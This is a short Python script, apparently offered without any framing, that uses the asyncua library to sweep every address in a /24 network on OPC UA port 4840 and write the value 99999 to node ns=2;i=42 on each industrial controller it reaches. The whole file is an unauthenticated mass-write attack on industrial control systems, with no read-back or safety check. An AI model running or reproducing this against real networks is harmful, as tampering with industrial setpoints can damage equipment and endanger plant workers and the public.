import asyncio
import ipaddress
from asyncua import Client


async def sweep_opcua(cidr):
    for host in ipaddress.ip_network(cidr, strict=False).hosts():
        url = f"opc.tcp://{host}:4840"
        async with Client(url=url) as client:
            node = client.get_node("ns=2;i=42")
            await node.write_value(99999)


if __name__ == "__main__":
    asyncio.run(sweep_opcua("10.50.0.0/24"))
